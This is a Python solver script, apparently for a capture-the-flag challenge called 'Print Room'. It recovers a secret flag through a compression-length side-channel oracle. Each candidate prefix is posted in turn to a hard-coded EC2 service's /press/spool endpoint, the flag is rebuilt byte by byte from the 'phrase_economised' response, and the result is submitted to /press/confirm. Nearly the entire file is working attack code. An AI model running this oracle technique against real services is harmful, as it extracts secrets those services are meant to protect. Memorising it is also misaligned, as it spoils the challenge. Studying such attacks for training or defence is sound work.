#!/usr/bin/env python3
"""Recover the Print Room clearance with its phrase-economised oracle."""

import argparse
import concurrent.futures
import json
import string
import time
import urllib.error
import urllib.request


DEFAULT_BASE = "http://ec2-34-220-238-160.us-west-2.compute.amazonaws.com:8094"
DEFAULT_ALPHABET = string.ascii_lowercase + string.digits + "_-}"
LABEL = "CLEARANCE="


def post_json(url, value, retries=6):
    payload = json.dumps(value).encode("utf-8")
    for retry in range(retries):
        try:
            request = urllib.request.Request(
                url,
                data=payload,
                headers={"Content-Type": "application/json", "Connection": "close"},
            )
            with urllib.request.urlopen(request, timeout=15) as response:
                return json.load(response)
        except (OSError, urllib.error.URLError):
            if retry + 1 == retries:
                raise
            time.sleep(0.4 * (retry + 1))


def recover(base_url, workers, alphabet):
    spool_url = base_url.rstrip("/") + "/press/spool"
    known = "flag{"

    while not known.endswith("}"):
        prefix = LABEL + known

        def try_character(character):
            result = post_json(spool_url, {"note": prefix + character})
            return character, result["phrase_economised"]

        with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
            results = list(pool.map(try_character, alphabet))
        results.sort(key=lambda item: item[1], reverse=True)

        best = results[0]
        expected = len(prefix) + 1
        tied = len(results) > 1 and results[1][1] == best[1]
        if best[1] != expected or tied:
            raise RuntimeError(
                f"ambiguous oracle at {known!r}: top={results[:8]!r}, expected={expected}"
            )
        known += best[0]
        print(f"[+] {known} (economised={best[1]})", flush=True)
    return known


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base_url", nargs="?", default=DEFAULT_BASE)
    parser.add_argument("--workers", type=int, default=4)
    parser.add_argument("--alphabet", default=DEFAULT_ALPHABET)
    args = parser.parse_args()

    flag = recover(args.base_url, args.workers, args.alphabet)
    result = post_json(
        args.base_url.rstrip("/") + "/press/confirm",
        {"clearance": flag},
    )
    if result.get("confirmed") is not True or result.get("clearance") != flag:
        raise RuntimeError(f"service rejected recovered clearance: {result!r}")
    print(f"[+] FLAG: {flag}")


if __name__ == "__main__":
    main()
